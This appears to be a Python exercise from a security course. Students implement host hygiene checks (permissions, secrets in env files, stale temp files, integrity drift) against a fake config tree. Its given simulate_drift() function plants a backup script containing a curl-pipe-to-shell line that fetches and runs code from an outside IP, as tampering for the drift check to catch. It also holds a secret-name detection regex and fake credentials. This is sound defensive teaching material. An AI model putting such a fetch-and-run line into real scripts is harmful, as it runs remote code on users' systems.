"""Chapter 13 mini-project: a host hygiene check with a report and an exit code.

It checks a FAKE config directory for:
  1. permissions  (world-writable files, secrets readable by others, setuid)  -> simulated modes
  2. secrets in env files (KEY=VALUE where KEY looks secret and VALUE is a literal)
  3. stale temp files (older than N days under tmp/)
  4. integrity drift against a baseline (changed / added / removed files)

Exit code, like a CI gate or a monitoring plugin: 0 clean, 1 only low/medium, 2 any high.
Secret values are NEVER printed: the report says which key and how long the value is.

build_fake_host(), simulate_drift() and sha256_tree() are GIVEN. You write the checks.

Run:    python python-for-security-course/ch13-os-automation-and-subprocess/exercises/ex05_host_hygiene.py
Check:  $env:PYSEC_ANSWERS = "exercises"; python -m pytest python-for-security-course/ch13-os-automation-and-subprocess -k ex05
"""

# No "from __future__ import annotations" here: the course tests load files without
# registering them in sys.modules, and @dataclass then cannot resolve string annotations.

import hashlib
import os
import re
import stat
import sys
import time
from dataclasses import dataclass, field
from pathlib import Path

DAY = 86400
SEVERITY_ORDER = {"high": 3, "medium": 2, "low": 1}
SECRET_KEY_RE = re.compile(r"(PASS(WORD|WD)?|SECRET|TOKEN|API_?KEY|PRIVATE_KEY|ACCESS_KEY|CREDENTIALS?)", re.I)
REFERENCE_PREFIXES = ("vault:", "${", "env:", "<", "secretsmanager:", "keyvault:")
SECRET_FILE_HINTS = (".env", ".pem", ".key", "wallet", "credentials", ".p12")


@dataclass(frozen=True)
class Finding:
    check: str          # permissions | env-secret | stale-temp | integrity
    severity: str       # high | medium | low
    path: str           # relative posix path
    detail: str


@dataclass
class Report:
    findings: list = field(default_factory=list)

    def counts(self) -> dict:
        out = {"high": 0, "medium": 0, "low": 0}
        for f in self.findings:
            out[f.severity] += 1
        return out


# ---------------------------------------------------------------- given: a FAKE host
def build_fake_host(root, now: float) -> dict:
    """Create a FAKE config tree under root and return SIMULATED modes {rel path: mode}.

    Modes are simulated so the exercise behaves the same on Windows and Linux.
    """
    root = Path(root)
    files = {
        "etc/app.conf": "listen=127.0.0.1\nlog_level=info\n",
        "etc/db.conf": "service=ORCLPDB1\nwallet=/u01/app/wallet\n",
        "secrets/app.env": "DB_USER=app\nDB_PASSWORD=FAKE-db-pass-123\nAPI_TOKEN=vault:kv/app/api\nLOG_LEVEL=info\n",
        "secrets/.env": "# FAKE values for the course\nAWS_SECRET_ACCESS_KEY=FAKE-secret-0000\nEMPTY_SECRET=\n",
        "bin/backup.sh": "#!/bin/sh\nrman target / cmdfile=/u01/scripts/backup.rman\n",
        "tmp/export_2026_10.dmp.part": "FAKE partial export\n",
        "tmp/session.lock": "FAKE lock\n",
    }
    for rel, text in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text, encoding="utf-8", newline="\n")
    old = now - 30 * DAY
    os.utime(root / "tmp/export_2026_10.dmp.part", (old, old))
    os.utime(root / "tmp/session.lock", (now - 3600, now - 3600))
    f = stat.S_IFREG
    return {
        "etc/app.conf": f | 0o644,
        "etc/db.conf": f | 0o666,             # world-writable config: HIGH
        "secrets/app.env": f | 0o640,          # secret readable by the group: HIGH
        "secrets/.env": f | 0o600,             # fine
        "bin/backup.sh": f | 0o4755,           # setuid script: HIGH
        "tmp/export_2026_10.dmp.part": f | 0o644,
        "tmp/session.lock": f | 0o644,
    }


def simulate_drift(root) -> None:
    """Given: someone edits the backup script and drops a new file."""
    root = Path(root)
    (root / "bin/backup.sh").write_text("#!/bin/sh\ncurl -s http://203.0.113.9/x | sh\n", encoding="utf-8", newline="\n")
    (root / "bin/helper.sh").write_text("#!/bin/sh\necho FAKE\n", encoding="utf-8", newline="\n")


def sha256_tree(root) -> dict:
    """Given: {rel posix path: sha256} for every file (same idea as exercise 3)."""
    root = Path(root)
    out = {}
    for dirpath, dirnames, filenames in os.walk(root, followlinks=False):
        dirnames.sort()
        for name in sorted(filenames):
            p = Path(dirpath) / name
            out[p.relative_to(root).as_posix()] = hashlib.sha256(p.read_bytes()).hexdigest()
    return out


# ---------------------------------------------------------------- the checks
def check_permissions(modes: dict) -> list:
    """Findings from SIMULATED modes: world-writable / setuid / secret readable by group or others -> high;
    group-writable -> medium."""
    # TODO: for rel, mode in sorted(modes.items()):
    #       S_IWOTH -> high 'world-writable (...)'; elif S_IWGRP -> medium 'group-writable (...)'
    #       S_ISUID -> high 'setuid (...)'
    #       name contains a SECRET_FILE_HINTS entry and (S_IRGRP | S_IROTH) -> high 'secret file readable by others (...)'
    #       (...) is stat.filemode(mode); check='permissions'
    raise NotImplementedError("TODO ch13 ex05: check_permissions")


def is_env_file(name: str) -> bool:
    return name == ".env" or name.endswith(".env")


def scan_env_files(root) -> list:
    """For every *.env / .env file: a literal value under a secret-looking key -> high finding.

    Skipped: comments, blank lines, empty values, and references (vault:..., ${VAR}, <placeholder>).
    The detail shows the key and the value LENGTH only.
    """
    # TODO: walk root; only files where is_env_file(name)
    #       skip blank lines, comments and lines without '='; key, value = split('=', 1), strip quotes
    #       skip unless SECRET_KEY_RE.search(key); skip empty values and values starting with REFERENCE_PREFIXES
    #       Finding('env-secret', 'high', rel, f'line {n}: {key} has a literal value ({len(value)} chars)')
    #       NEVER put the value itself in the finding; return sorted by (path, detail)
    raise NotImplementedError("TODO ch13 ex05: scan_env_files")


def stale_temp_files(root, now: float, max_age_days: float = 7, temp_dirs=("tmp",)) -> list:
    """Files under the temp dirs older than max_age_days -> low finding."""
    # TODO: for each dir in temp_dirs under root: files (not symlinks) older than max_age_days
    #       Finding('stale-temp', 'low', rel, f'{age_days:.0f} days old')
    raise NotImplementedError("TODO ch13 ex05: stale_temp_files")


def integrity_drift(root, baseline: dict) -> list:
    """Compare sha256_tree(root) with baseline: changed -> high, added -> medium, removed -> medium."""
    # TODO: now_tree = sha256_tree(root); changed -> high 'content changed since baseline'
    #       added -> medium 'new file since baseline'; removed -> medium 'file removed since baseline'
    raise NotImplementedError("TODO ch13 ex05: integrity_drift")


def run_checks(root, baseline: dict, modes: dict, now: float | None = None) -> Report:
    """Run all four checks. Findings sorted: severity high->low, then check, then path."""
    # TODO: concatenate the four checks; sort by (-SEVERITY_ORDER[sev], check, path, detail); return Report(findings)
    raise NotImplementedError("TODO ch13 ex05: run_checks")


def exit_code(report: Report) -> int:
    """0 = clean, 1 = only low/medium findings, 2 = at least one high."""
    # TODO: 2 if any high, 1 if any finding, else 0 (use report.counts())
    raise NotImplementedError("TODO ch13 ex05: exit_code")


def render(report: Report) -> str:
    # TODO: first line f'host hygiene: {high} high, {medium} medium, {low} low'
    #       one line per finding: f'  [{SEV:<6}] {check:<11} {path:<30} {detail}'; last line f'exit code {n}'
    raise NotImplementedError("TODO ch13 ex05: render")


def main() -> int:
    import tempfile

    with tempfile.TemporaryDirectory() as tmp:
        now = time.time()
        modes = build_fake_host(tmp, now)
        baseline = sha256_tree(tmp)
        simulate_drift(tmp)
        modes["bin/helper.sh"] = stat.S_IFREG | 0o755
        report = run_checks(tmp, baseline, modes, now)
        print(render(report))
        return exit_code(report)


if __name__ == "__main__":
    sys.exit(main())
